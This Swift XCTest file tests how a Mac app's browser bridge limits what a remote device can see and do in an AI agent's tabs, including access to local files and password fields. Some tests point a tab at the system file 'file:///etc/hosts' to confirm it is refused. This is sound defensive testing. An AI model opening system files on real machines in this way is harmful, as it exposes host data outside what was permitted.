        // An act that failed before it reached the page gives the refusal back; one that went keeps it lifted.
        tab.undoAgentInput()
        XCTAssertEqual(connection.sent.last, .refuseDownloads(tab: tab.id, isRefused: true))
        tab.noteAgentInput()
        XCTAssertEqual(connection.sent.last, .refuseDownloads(tab: tab.id, isRefused: false))
        connection.eventHandler?(.externalApp(tab: tab.id, request: BrowserExternalAppRequest(
            url: "mailto:billing@example.test", origin: "https://example.com", userGesture: true, remembered: true)))
        XCTAssertTrue(apps.opened.isEmpty, "another app still waits for the Mac")
        XCTAssertNotNil(tab.externalAppQuestion)
        tab.answerExternalApp(open: false, alwaysAllow: false)

        // A blocked pop-up the agent's page opens as a tab is the agent's.
        connection.eventHandler?(.newWindow(tab: tab.id, url: "https://example.com/receipt.pdf", background: false, userGesture: true))
        let opened = try XCTUnwrap(client.tabs(forSession: task.id).last)
        XCTAssertTrue(opened.openedByAgent)
        XCTAssertFalse(connection.sent.contains(.refuseDownloads(tab: opened.id, isRefused: true)))

        // A remote click again; its download, refused in an empty pop-up the page opened for it, closes that pop-up and
        // says so on the tab.
        let clicked = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .click(x: 5, y: 5), permit: RemoteTabPermit())
        XCTAssertNil(clicked)
        var told: [String] = []
        tab.addEventObserver { if case let .remoteDownloadStopped(_, name) = $0 { told.append(name) } }
        connection.eventHandler?(.popupOpened(tab: 95, opener: tab.id, url: "about:blank", background: false))
        let blank = try XCTUnwrap(client.tabs(forSession: task.id).first { $0.id == 95 })
        connection.eventHandler?(.remoteDownloadStopped(tab: blank.id, fileName: "receipt.pdf"))
        XCTAssertNil(client.tabs(forSession: task.id).first { $0.id == 95 }, "the empty pop-up closed")
        XCTAssertEqual(told, ["receipt.pdf"])

        // A password field that took the keyboard (a Tab) before the host said so is protected before the text goes in.
        XCTAssertFalse(tab.isPasswordFieldFocused)
        connection.focusedField = "password"
        before = connection.calls.count
        let typed = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .text("hunter2"), permit: RemoteTabPermit())
        XCTAssertNil(typed)
        XCTAssertTrue(tab.vaultFills.holdShownDocument(in: []))
        let typing = connection.calls.dropFirst(before).map(\.method)
        XCTAssertLessThan(try XCTUnwrap(typing.firstIndex(of: "Runtime.evaluate")), try XCTUnwrap(typing.firstIndex(of: "Input.insertText")))

        // A page's dialog is what the tab waits on, for the remote to say, and holds it from the remote.
        connection.eventHandler?(.javaScriptDialog(tab: tab.id, dialog: BrowserJavaScriptDialog(
            id: 3, kind: .confirm, message: "Leave?", defaultPrompt: "", origin: "https://example.com", isReload: false)))
        let waiting = try await bridge.browserTabs(taskID: taskID).get()
        XCTAssertEqual(waiting.first { $0.tabId == tabID }?.waiting, "javaScriptDialog")
        let underDialog = await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 640, maxHeight: 640)
        guard case let .failure(dialogRefusal) = underDialog else { return XCTFail("A page under its dialog was pictured") }
        XCTAssertEqual(dialogRefusal.code, .notAllowed)

        // A held tab's title is its address's: a file's does not name the page the tab moves to next.
        client.rememberTabs(BrowserRememberedTabs(addresses: ["https://example.com", "file:///etc/hosts"], keys: [UUID(), UUID()],
                                                  titles: ["Example", "hosts"], favicons: [nil, nil], fronted: 0),
                            forSession: other.id)
        _ = try await bridge.browserTabs(taskID: other.id.uuidString).get()
        let held = try XCTUnwrap(client.tabs(forSession: other.id).last)
        XCTAssertEqual(held.titleAddress, "file:///etc/hosts")
        connection.eventHandler?(.address(tab: held.id, url: "https://example.com/next"))
        let next = try await bridge.browserTabs(taskID: other.id.uuidString).get()
        XCTAssertNil(next.last?.title)
    }

    /// A file outside the task's files shows to a remote device only as the page the task's agent opened in that tab
    /// (`browser_navigate`, `BrowserTab.noteAgentOpened`): listed by its address and title, pictured and driven there.
    /// The remote's own opening of it, the page moving to another file (and a frame showing one), and the tab after the
    /// agent opened another address stay refused, though the tab closes from there; a tab opened again after Yardlet
    /// restarted knows of no such page.
    func testTheFileTheAgentOpenedInATabShowsToARemoteDeviceAndNoOtherFile() async throws {
        let base = FileManager.default.temporaryDirectory.appending(path: "remote-agent-file-\(UUID().uuidString)")
        let work = base.appending(path: "work"), scratch = base.appending(path: "scratch")
        try FileManager.default.createDirectory(at: work, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: scratch, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: base) }
        try Data("<p>queue</p>".utf8).write(to: scratch.appending(path: "queue.html"))
        try Data("<p>other</p>".utf8).write(to: scratch.appending(path: "other.html"))
        let queue = scratch.appending(path: "queue.html").absoluteString
        let other = scratch.appending(path: "other.html").absoluteString
        let task = SessionRecord(harness: .claudeCode, workspaceURL: work, runtimeExecutableURL: URL(filePath: "/tmp/claude"),
                                 title: "Posting queue")
        let restarted = SessionRecord(harness: .claudeCode, workspaceURL: work, runtimeExecutableURL: URL(filePath: "/tmp/claude"),
                                      title: "Restarted")
        let model = try Self.model(sessions: [task, restarted], transcripts: [:])
        let connection = AnsweringHostConnection()
        let client = BrowserHostClient(idleGrace: .seconds(60)) { connection }
        let bridge = AppModelRemoteBridge(model: model, browser: RemoteTabBridge.Environment(client: { client }))
        let tab = try client.openTab(forSession: task.id, url: "about:blank", viewport: .offscreenDefault)
        let taskID = task.id.uuidString, tabID = tab.key.uuidString
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID)])
        func show(_ address: String, child: String? = nil) {
            connection.eventHandler?(.address(tab: tab.id, url: address))
            connection.eventHandler?(.title(tab: tab.id, title: "Posting queue"))
            let children = child.map { #","childFrames":[{"frame":{"id":"child","parentId":"main","loaderId":"C1","url":"\#($0)"}}]"# } ?? ""
            connection.frameTree = #"{"frameTree":{"frame":{"id":"main","loaderId":"L1","url":"\#(address)"}"# + children + "}}"
        }
        func pictured() async -> RemoteErrorCode? {
            switch await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 640, maxHeight: 640) {
            case .success: nil
            case let .failure(error): error.code
            }
        }
        func listed() async throws -> RemoteBrowserTab? {
            try await bridge.browserTabs(taskID: taskID).get().first { $0.tabId == tabID }
        }

        // Shown in the tab, not opened there by the agent: named by its scheme alone, neither pictured nor driven.
        show(queue)
        let unopened = try await listed()
        XCTAssertEqual(unopened?.url, "file://")
        XCTAssertNil(unopened?.title)
        let unopenedPicture = await pictured()
        XCTAssertEqual(unopenedPicture, .notAllowed)

        // The agent opened it there: listed, pictured and driven, its own reload included.
        tab.noteAgentOpened(queue)
        let opened = try await listed()
        XCTAssertEqual(opened?.url, queue)
        XCTAssertEqual(opened?.title, "Posting queue")
        let openedPicture = await pictured()
        XCTAssertNil(openedPicture)
        let clicked = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .click(x: 5, y: 5), permit: RemoteTabPermit())
        XCTAssertNil(clicked)
        let reloaded = await bridge.tabInput(taskID: taskID, tabID: tabID, input: RemoteTabInput(kind: .navigate, action: "reload"),
                                             permit: RemoteTabPermit())
        XCTAssertNil(reloaded)

        // The remote device's own opening of a file stays refused, of that same file too.
        for (address, inTab) in [(queue, tabID), (queue, nil), (other, tabID)] as [(String, String?)] {
            let refused = await bridge.openTab(taskID: taskID, tabID: inTab, address: address, permit: RemoteTabPermit())
            guard case let .failure(error) = refused else { return XCTFail("The remote opened \(address)") }
            XCTAssertEqual(error.code, .notAllowed, address)
        }

        // The page moves to another file (a link, a script, Back): refused; back on the agent's file, shown again. A frame
        // of the agent's page that shows another file keeps the picture too.
        show(other)
        let moved = await pictured()
        XCTAssertEqual(moved, .notAllowed)
        let movedListing = try await listed()
        XCTAssertEqual(movedListing?.url, "file://")
        let movedInput = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .click(x: 5, y: 5), permit: RemoteTabPermit())
        XCTAssertEqual(movedInput?.code, .notAllowed)
        show(queue)
        let back = await pictured()
        XCTAssertNil(back)
        show(queue, child: other)
        let framed = await pictured()
        XCTAssertEqual(framed, .notAllowed)

        // The agent opens another file in the tab: that one shows, the first no longer; after it opens a site, neither.
        tab.noteAgentOpened(other)
        show(other)
        let next = await pictured()
        XCTAssertNil(next)
        show(queue)
        let previous = await pictured()
        XCTAssertEqual(previous, .notAllowed)
        tab.noteAgentOpened("https://example.com/")
        show(other)
        let afterSite = await pictured()
        XCTAssertEqual(afterSite, .notAllowed)
        // Listed only as `file://`, it still closes from there: a close shows and drives nothing of the page.
        let closed = await bridge.closeTab(taskID: taskID, tabID: tabID, permit: RemoteTabPermit())
        XCTAssertNil(closed)
        XCTAssertTrue(connection.sent.contains(.requestClose(tab: tab.id)))

        // A tab opened again after Yardlet restarted does not know who opened its file: it stays the host's.
        client.rememberTabs(BrowserRememberedTabs(addresses: [queue], keys: [UUID()], titles: ["Posting queue"], favicons: [nil],
                                                  fronted: 0), forSession: restarted.id)
        _ = try await bridge.browserTabs(taskID: restarted.id.uuidString).get()
        let restoredTab = try XCTUnwrap(client.tabs(forSession: restarted.id).first, "opened again for the watch")
        connection.eventHandler?(.address(tab: restoredTab.id, url: queue))
        XCTAssertNil(restoredTab.agentOpenedFile)
        let reopened = try await bridge.browserTabs(taskID: restarted.id.uuidString).get()
        XCTAssertEqual(reopened.map(\.url), ["file://"])
    }

    /// A `file:` page the task's conversation names is one of the task's files to a remote device, wherever it is: listed
    /// by its address and title, pictured, driven, and opened from there. A link from it to another file the conversation
    /// names shows too; a page it does not name stays the host's.
    func testAFilePageTheConversationNamesShowsToARemoteDevice() async throws {
        let made = FileManager.default.temporaryDirectory.appending(path: "remote-named-page-\(UUID().uuidString)")
        let base = URL(filePath: try XCTUnwrap(RemoteFileReader.realPath({
            try? FileManager.default.createDirectory(at: made, withIntermediateDirectories: true)
            return made.path(percentEncoded: false)
        }())), directoryHint: .isDirectory)
        defer { try? FileManager.default.removeItem(at: made) }
        let work = base.appending(path: "work"), scratch = base.appending(path: "scratch")
        try FileManager.default.createDirectory(at: work, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: scratch, withIntermediateDirectories: true)
        for name in ["queue.html", "notes.html", "other.html"] {
            try Data("<p>\(name)</p>".utf8).write(to: scratch.appending(path: name))
        }
        let queue = scratch.appending(path: "queue.html").absoluteString
        let notes = scratch.appending(path: "notes.html").absoluteString
        let other = scratch.appending(path: "other.html").absoluteString
        let task = SessionRecord(harness: .claudeCode, workspaceURL: work, runtimeExecutableURL: URL(filePath: "/tmp/claude"),
                                 title: "Posting queue")
        let answer = "The queue is [here](\(scratch.path(percentEncoded: false))/queue.html), its notes in "
            + "`\(scratch.path(percentEncoded: false))/notes.html`."
        let model = try Self.model(sessions: [task], transcripts: [task.id: [
            TranscriptEntry(content: .user(text: "Make the queue page")),
            TranscriptEntry(content: .assistant(text: answer, isStreaming: false))]])
        let connection = AnsweringHostConnection()
        let client = BrowserHostClient(idleGrace: .seconds(60)) { connection }
        let bridge = AppModelRemoteBridge(model: model, browser: RemoteTabBridge.Environment(client: { client }))
        let tab = try client.openTab(forSession: task.id, url: "about:blank", viewport: .offscreenDefault)
        let taskID = task.id.uuidString, tabID = tab.key.uuidString
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID)])
        func show(_ address: String) {
            connection.eventHandler?(.address(tab: tab.id, url: address))
            connection.eventHandler?(.title(tab: tab.id, title: "Posting queue"))
            connection.frameTree = #"{"frameTree":{"frame":{"id":"main","loaderId":"L1","url":"\#(address)"}}}"#
        }
        func pictured() async -> RemoteErrorCode? {
            switch await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 640, maxHeight: 640) {
            case .success: nil
            case let .failure(error): error.code
            }
        }
        func listed() async throws -> RemoteBrowserTab? {
            try await bridge.browserTabs(taskID: taskID).get().first { $0.tabId == tabID }
        }

        show(queue)
        let shown = try await listed()
        XCTAssertEqual(shown?.url, queue)
        XCTAssertEqual(shown?.title, "Posting queue")
        let shownPicture = await pictured()
        XCTAssertNil(shownPicture)
        let clicked = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .click(x: 5, y: 5), permit: RemoteTabPermit())
        XCTAssertNil(clicked)
        // A link on it to the notes, which the answer names in code: shown there too.
        show(notes)
        let linked = await pictured()
        XCTAssertNil(linked)
        // A page the conversation does not name stays the host's.
        show(other)
        let unnamed = try await listed()
        XCTAssertEqual(unnamed?.url, "file://")
        let unnamedPicture = await pictured()
        XCTAssertEqual(unnamedPicture, .notAllowed)
        // The remote device opens a named file itself; not an unnamed one.
        let opened = await bridge.openTab(taskID: taskID, tabID: nil, address: queue, permit: RemoteTabPermit())
        XCTAssertNotEqual(try opened.get(), tabID, "In a tab of its own")
        let refused = await bridge.openTab(taskID: taskID, tabID: nil, address: other, permit: RemoteTabPermit())
        guard case let .failure(error) = refused else { return XCTFail("The remote opened a file the conversation does not name") }
        XCTAssertEqual(error.code, .notAllowed)
        await model.shutdown()
    }

    func testRemoteTabCaptureAwaitsResizeKeepsViewportTruthAndUsesFastIOSurfacePath() async throws {
        let folder = FileManager.default.temporaryDirectory.appending(path: "remote-tab-surface-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: folder) }
        let task = SessionRecord(harness: .claudeCode, workspaceURL: folder, runtimeExecutableURL: URL(filePath: "/tmp/claude"),
                                 title: "Surface perf")
        let model = try Self.model(sessions: [task], transcripts: [:])
        let connection = AnsweringHostConnection()
        let client = BrowserHostClient(idleGrace: .seconds(60), agentVisibleWindow: .milliseconds(20)) { connection }
        var currentSurface: (frame: BrowserFrame, surface: IOSurfaceRef)?
        let bridge = AppModelRemoteBridge(model: model, browser: RemoteTabBridge.Environment(
            client: { client }, usesMacEditingCommands: true, marksTypedSecrets: { true },
            latestSurface: { _ in currentSurface }))
        let signals = SignalRecorder()
        bridge.setChangeHandler { signals.record($0) }

        // Open tab on a 1x display viewport to verify mobile emulation bumps CEF scale to 2x.
        let oneX = BrowserViewport(width: 1280, height: 800, scale: 1)
        let tab = try client.openTab(forSession: task.id, url: "https://example.com/app", viewport: oneX)
        connection.eventHandler?(.address(tab: tab.id, url: "https://example.com/app"))
        let taskID = task.id.uuidString, tabID = tab.key.uuidString

        // Multi-watcher priority: a newer desktop watcher wins over an earlier phone watcher instead of clamping to 390px.
        let phone = RemoteTabViewport(width: 390, height: 844, mobile: true)
        let desktop = RemoteTabViewport(width: 1200, height: 800, mobile: false)
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID, viewport: phone)])
        await tab.waitForEmulation()
        XCTAssertEqual(tab.viewport?.width, 390)
        XCTAssertEqual(tab.viewport?.height, 844)
        XCTAssertEqual(tab.viewport?.scale, 2, "mobile emulation must scale CEF backing buffer to 2x on 1x hosts")

        await bridge.setWatchedTabs([
            RemoteTabWatch(taskID: taskID, tabID: tabID, viewport: phone),
            RemoteTabWatch(taskID: taskID, tabID: tabID, viewport: desktop)
        ])
        await tab.waitForEmulation()
        XCTAssertEqual(tab.viewport?.width, 1200, "newer desktop watcher must not be clamped to stale phone width")
        XCTAssertEqual(tab.viewport?.height, 800)
        XCTAssertEqual(tab.viewport?.scale, 1, "desktop emulation restores host scale")

        // Emulation resize must still reach CEF even if an attached panel skipped reporting (e.g. empty bounds).
        client.attachPanel(to: tab)
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID, viewport: phone)])
        // captureTab awaits the in-flight sizeForRemote before capturing.
        connection.layout = (width: 390, height: 844, pageY: 0, ratio: 2)
        // Return a real JPEG whose pixel width disagrees with 390*2 (simulating a mismatched backing buffer on unclipped shot).
        let mismatchJPEG = try XCTUnwrap(Self.makeSolidJPEG(width: 400, height: 600))
        connection.screenshotData = mismatchJPEG
        let cdpFrame = try await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 1170, maxHeight: 2532).get()
        XCTAssertEqual(tab.viewport?.width, 390, "captureTab awaited sizeForRemote and applied CEF resize despite attached panel")
        XCTAssertEqual(tab.viewport?.scale, 2)
        XCTAssertEqual(cdpFrame.viewportWidth, 390, "never overwrite viewportWidth with mismatched JPEG pixel widths")
        XCTAssertEqual(cdpFrame.viewportHeight, 844)
        XCTAssertEqual(cdpFrame.width, 400, "actual JPEG pixel dimensions are read on clipped fallback too")
        XCTAssertEqual(cdpFrame.height, 600)
        client.detachPanel(from: tab)

        // Fast IOSurface capture path: 780x1688 (390x844 @ 2x) with red top half and blue bottom half.
        let surface = try XCTUnwrap(Self.makeTestIOSurface(width: 780, height: 1688))
        let surfaceFrame = BrowserFrame(layer: .view, surface: 42, pixelWidth: 780, pixelHeight: 1688,
                                        sequence: 10, paintedAt: 0, source: "accelerated")
        currentSurface = (surfaceFrame, surface)

        // Pipe-ahead guard: before MainActor receives `.frame(sequence: 10)`, latestSurface is ahead of MainActor
        // event order and must be rejected (falling back to CDP).
        let callsBeforeAhead = connection.calls.count
        let aheadFallback = try await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 390, maxHeight: 844).get()
        XCTAssertTrue(connection.calls.dropFirst(callsBeforeAhead).contains { $0.method == "Page.captureScreenshot" },
                      "a surface whose sequence has not yet reached MainActor must not bypass event ordering")
        XCTAssertEqual(aheadFallback.viewportWidth, 390)

        // Deliver the frame event on MainActor: now sequence 10 is in order and > minimumValidFrameSequence.
        connection.eventHandler?(.frame(tab: tab.id, frame: surfaceFrame))
        // First IOSurface capture verifies frame tree once (Page.enable was already sent, so only 1 Page.getFrameTree).
        let callsBeforeFirst = connection.calls.count
        let firstSurface = try await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 390, maxHeight: 844).get()
        let firstMethods = connection.calls.dropFirst(callsBeforeFirst).map(\.method)
        XCTAssertFalse(firstMethods.contains("Page.captureScreenshot"), "IOSurface fast path must skip CDP screenshot")
        XCTAssertFalse(firstMethods.contains("Page.getLayoutMetrics"))
        XCTAssertFalse(firstMethods.contains("Runtime.evaluate"))
        XCTAssertEqual(firstMethods, ["Page.getFrameTree"])
        XCTAssertEqual(firstSurface.width, 390)
        XCTAssertEqual(firstSurface.height, 844)
        XCTAssertEqual(firstSurface.viewportWidth, 390)
        XCTAssertEqual(firstSurface.viewportHeight, 844)
        XCTAssertFalse(IOSurfaceIsInUse(surface), "PinnedSurface must release IOSurface use count after encoding")

        // Verify orientation and channel order (top half red, bottom half blue).
        let source = try XCTUnwrap(CGImageSourceCreateWithData(firstSurface.image as CFData, nil))
        let cgImage = try XCTUnwrap(CGImageSourceCreateImageAtIndex(source, 0, nil))
        let bitmap = NSBitmapImageRep(cgImage: cgImage)
        let topColor = try XCTUnwrap(bitmap.colorAt(x: bitmap.pixelsWide / 2, y: 20)?.usingColorSpace(.sRGB))
        let bottomColor = try XCTUnwrap(bitmap.colorAt(x: bitmap.pixelsWide / 2, y: bitmap.pixelsHigh - 20)?.usingColorSpace(.sRGB))
        XCTAssertGreaterThan(topColor.redComponent, 0.7)
        XCTAssertLessThan(topColor.blueComponent, 0.3)
        XCTAssertGreaterThan(bottomColor.blueComponent, 0.7)
        XCTAssertLessThan(bottomColor.redComponent, 0.3)

        // Second consecutive capture on the unchanged https: document makes ZERO CDP calls and schedules a crisp settle paint.
        let callsBeforeSecond = connection.calls.count
        let paintedBefore = signals.changes.filter { if case .tabPainted = $0 { true } else { false } }.count
        let secondSurface = try await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 390, maxHeight: 844).get()
        XCTAssertEqual(connection.calls.count, callsBeforeSecond, "steady-state IOSurface capture should make 0 CDP calls")
        XCTAssertEqual(secondSurface.width, 390)
        try await waitUntilAsync {
            signals.changes.filter { if case .tabPainted = $0 { true } else { false } }.count > paintedBefore
        }

        // Security — stale IOSurface after navigation: navigating from an outside file: page to https: invalidates
        // sequence 10 so the old surface cannot be encoded until a fresh post-navigation frame arrives on MainActor.
        connection.eventHandler?(.address(tab: tab.id, url: "file:///etc/hosts"))
        let fileSurfaceFrame = BrowserFrame(layer: .view, surface: 42, pixelWidth: 780, pixelHeight: 1688,
                                            sequence: 11, paintedAt: 0, source: "accelerated")
        currentSurface = (fileSurfaceFrame, surface)
        connection.eventHandler?(.frame(tab: tab.id, frame: fileSurfaceFrame))
        connection.eventHandler?(.address(tab: tab.id, url: "https://example.com/after-file"))
        connection.eventHandler?(.newDocument(tab: tab.id, url: "https://example.com/after-file"))
        let callsAfterNav = connection.calls.count
        _ = try await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 390, maxHeight: 844).get()
        XCTAssertTrue(connection.calls.dropFirst(callsAfterNav).contains { $0.method == "Page.captureScreenshot" },
                      "stale surface from before navigation must fall back to CDP instead of leaking prior page pixels")

        // Security — stale IOSurface after emulation change (mobile toggled at identical pixel dimensions):
        // Use a 2x tab so both mobile=true and mobile=false have exact 780x1688 backing pixels; toggling mobile
        // must still invalidate earlier surface sequences via `minimumValidFrameSequence`.
        let retinaTab = try client.newTab(forSession: task.id, url: "https://example.com/toggle",
                                          viewport: BrowserViewport(width: 390, height: 844, scale: 2), select: true)
        connection.eventHandler?(.address(tab: retinaTab.id, url: "https://example.com/toggle"))
        let retinaTabID = retinaTab.key.uuidString
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: retinaTabID, viewport: phone)])
        await retinaTab.waitForEmulation()
        let preToggleFrame = BrowserFrame(layer: .view, surface: 42, pixelWidth: 780, pixelHeight: 1688,
                                          sequence: 12, paintedAt: 0, source: "accelerated")
        currentSurface = (preToggleFrame, surface)
        connection.eventHandler?(.frame(tab: retinaTab.id, frame: preToggleFrame))
        // Confirm sequence 12 takes the IOSurface fast path before the toggle.
        let callsBeforeToggle = connection.calls.count
        _ = try await bridge.captureTab(taskID: taskID, tabID: retinaTabID, maxWidth: 390, maxHeight: 844).get()
        XCTAssertFalse(connection.calls.dropFirst(callsBeforeToggle).contains { $0.method == "Page.captureScreenshot" })
        // Toggle mobile: true -> false at the exact same 390x844 @ 2x (780x1688 pixels).
        let desktopSameSize = RemoteTabViewport(width: 390, height: 844, mobile: false)
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: retinaTabID, viewport: desktopSameSize)])
        await retinaTab.waitForEmulation()
        XCTAssertEqual(retinaTab.viewport?.scale, 2)
        let callsAfterToggle = connection.calls.count
        _ = try await bridge.captureTab(taskID: taskID, tabID: retinaTabID, maxWidth: 390, maxHeight: 844).get()
        XCTAssertTrue(connection.calls.dropFirst(callsAfterToggle).contains { $0.method == "Page.captureScreenshot" },
                      "emulation toggle at identical 780x1688 pixel size must invalidate earlier surface sequence")
        retinaTab.close()

        // Switch back to the original phone-emulated tab and deliver fresh sequence 13 for subframe navigation check.
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID, viewport: phone)])
        await tab.waitForEmulation()
        let freshFrame = BrowserFrame(layer: .view, surface: 42, pixelWidth: 780, pixelHeight: 1688,
                                      sequence: 13, paintedAt: 0, source: "accelerated")
        currentSurface = (freshFrame, surface)
        connection.eventHandler?(.frame(tab: tab.id, frame: freshFrame))
        let callsBeforeFresh = connection.calls.count
        _ = try await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 390, maxHeight: 844).get()
        XCTAssertFalse(connection.calls.dropFirst(callsBeforeFresh).contains { $0.method == "Page.captureScreenshot" })

        // Security preserved on IOSurface fast path: a transient file: frame navigation (even if a newer frame paints)
        // refuses capture with `.notAllowed`.
        connection.eventHandler?(.devTools(tab: tab.id, message:
            #"{"method":"Page.frameNavigated","params":{"frame":{"id":"child","parentId":"main","loaderId":"F1","url":"file:///etc/hosts"}}}"#))
        let transientFileFrame = BrowserFrame(layer: .view, surface: 42, pixelWidth: 780, pixelHeight: 1688,
                                              sequence: 14, paintedAt: 0, source: "accelerated")
        currentSurface = (transientFileFrame, surface)
        connection.eventHandler?(.frame(tab: tab.id, frame: transientFileFrame))
        let blockedFile = await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 390, maxHeight: 844)
        guard case let .failure(fileError) = blockedFile else {
            return XCTFail("IOSurface fast path must block frames navigating to outside file: URLs")
        }
        XCTAssertEqual(fileError.code, .notAllowed)

        // Mismatched stale IOSurface dimensions fall back cleanly to CDP instead of sending a wrong-width frame.
        let staleSurface = try XCTUnwrap(Self.makeTestIOSurface(width: 1200, height: 800))
        let staleFrame = BrowserFrame(layer: .view, surface: 43, pixelWidth: 1200, pixelHeight: 800,
                                      sequence: 15, paintedAt: 0, source: "accelerated")
        currentSurface = (staleFrame, staleSurface)
        connection.eventHandler?(.frame(tab: tab.id, frame: staleFrame))
        let callsBeforeStale = connection.calls.count
        let fallback = try await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 390, maxHeight: 844).get()
        XCTAssertTrue(connection.calls.dropFirst(callsBeforeStale).contains { $0.method == "Page.captureScreenshot" },
                      "stale IOSurface size must fall back to CDP")
        XCTAssertEqual(fallback.viewportWidth, 390)

        // Security — when Page.enable fails, IOSurface fast path must NEVER be used.
        let noEnableTab = try client.newTab(forSession: task.id, url: "https://example.com/no-page-enable",
                                            viewport: BrowserViewport(width: 390, height: 844, scale: 2), select: true)
        connection.eventHandler?(.address(tab: noEnableTab.id, url: "https://example.com/no-page-enable"))
        let noEnableFrame = BrowserFrame(layer: .view, surface: 44, pixelWidth: 780, pixelHeight: 1688,
                                         sequence: 1, paintedAt: 0, source: "accelerated")
        currentSurface = (noEnableFrame, surface)
        connection.eventHandler?(.frame(tab: noEnableTab.id, frame: noEnableFrame))
        connection.refuses = ["Page.enable"]
        let callsBeforeNoEnable = connection.calls.count
        _ = try await bridge.captureTab(taskID: taskID, tabID: noEnableTab.key.uuidString, maxWidth: 390, maxHeight: 844).get()
        XCTAssertTrue(connection.calls.dropFirst(callsBeforeNoEnable).contains { $0.method == "Page.captureScreenshot" },
                      "IOSurface fast path must be disabled when Page.enable failed")
        connection.refuses = []

        // Deterministic multi-watcher tie-breaker: simultaneous viewports in a single setWatchedTabs call share the
        // same watchSequence and deterministically choose the wider viewport regardless of Set iteration order.
        for _ in 0..<8 {
            let tieBridge = AppModelRemoteBridge(model: model, browser: RemoteTabBridge.Environment(client: { client }))
            let tieTab = try client.newTab(forSession: task.id, url: "https://example.com/tie",
                                           viewport: .offscreenDefault, select: true)
            await tieBridge.setWatchedTabs([
                RemoteTabWatch(taskID: taskID, tabID: tieTab.key.uuidString, viewport: phone),
                RemoteTabWatch(taskID: taskID, tabID: tieTab.key.uuidString, viewport: desktop)
            ])
            await tieTab.waitForEmulation()
            XCTAssertEqual(tieTab.viewport?.width, 1200, "simultaneous watchers must deterministically tie-break to wider viewport")
            XCTAssertEqual(tieTab.viewport?.height, 800)
            await tieBridge.setWatchedTabs([])
            tieTab.close()
        }

        await bridge.setWatchedTabs([])
        await model.shutdown()
    }

    private static func makeTestIOSurface(width: Int, height: Int) -> IOSurfaceRef? {
        let properties: [CFString: Any] = [
            kIOSurfaceWidth: width,
            kIOSurfaceHeight: height,
            kIOSurfaceBytesPerElement: 4,
            kIOSurfacePixelFormat: OSType(0x4247_5241) // 'BGRA'
        ]
        guard let surface = IOSurfaceCreate(properties as CFDictionary) else { return nil }
        IOSurfaceLock(surface, [], nil)
        defer { IOSurfaceUnlock(surface, [], nil) }
        let base = IOSurfaceGetBaseAddress(surface).assumingMemoryBound(to: UInt8.self)
        let stride = IOSurfaceGetBytesPerRow(surface)
        for y in 0..<height {
            let row = base + y * stride
            let isTop = y < height / 2
            for x in 0..<width {
                let offset = x * 4
                row[offset + 0] = isTop ? 0 : 255   // B
                row[offset + 1] = 0                 // G
                row[offset + 2] = isTop ? 255 : 0   // R
                row[offset + 3] = 255               // A
            }
        }
        return surface
    }

    private static func makeSolidJPEG(width: Int, height: Int) -> Data? {
        guard let bitmap = NSBitmapImageRep(
            bitmapDataPlanes: nil, pixelsWide: width, pixelsHigh: height, bitsPerSample: 8, samplesPerPixel: 4,
            hasAlpha: true, isPlanar: false, colorSpaceName: .deviceRGB, bytesPerRow: 0, bitsPerPixel: 0
        ) else { return nil }
        return bitmap.representation(using: .jpeg, properties: [.compressionFactor: 0.7])
    }

    private static let frame = BrowserFrame(layer: .view, surface: 1, pixelWidth: 2560, pixelHeight: 1600, sequence: 1,
                                            paintedAt: 0, source: "accelerated")

    // MARK: - Commands through the window's paths

    func testCommandsGoThroughTheComposerTheCardAndTheStopButton() async throws {
        let adapter = FakeHarnessAdapter(kind: .claudeCode)
        let suite = testDefaultsSuite("RemoteBridgeTests")
        let defaults = try XCTUnwrap(UserDefaults(suiteName: suite))
        let model = AppModel(
            store: SessionStore(repository: InMemorySessionRepository()),
            runtimeSelections: RuntimeSelectionStore(defaults: defaults),
            registry: HarnessRegistry { _, _ in adapter },
            restoresIndexOnLaunch: false)
        let created = await model.createSession(harness: .claudeCode, workspaceURL: URL(filePath: "/tmp/remote-bridge-commands"),
                                                runtimeExecutableURL: URL(filePath: "/tmp/claude"), title: "Remote")
        let session = try XCTUnwrap(created)
        let bridge = AppModelRemoteBridge(model: model)
        let taskID = session.id.uuidString

        // Not attached yet: an answer has nowhere to go.
        let awaited28 = await bridge.perform(.answerApproval(taskID: taskID, requestID: "x", answer: .allowOnce))?.code
        XCTAssertEqual(awaited28,
                       .requestNotFound)
        let awaited29 = await bridge.perform(.stopTurn(taskID: taskID))?.code
        XCTAssertEqual(awaited29, .notRunning)
        let awaited30 = await bridge.perform(.markRead(taskID: UUID().uuidString))?.code
        XCTAssertEqual(awaited30, .notFound)

        // The composer's send: it attaches and sends, with the task's own settings.
        let awaited31 = await bridge.perform(.sendMessage(taskID: taskID, text: "Run the tests"))
        XCTAssertNil(awaited31)
        try await waitUntilAsync { await adapter.sentPrompts == ["Run the tests"] }

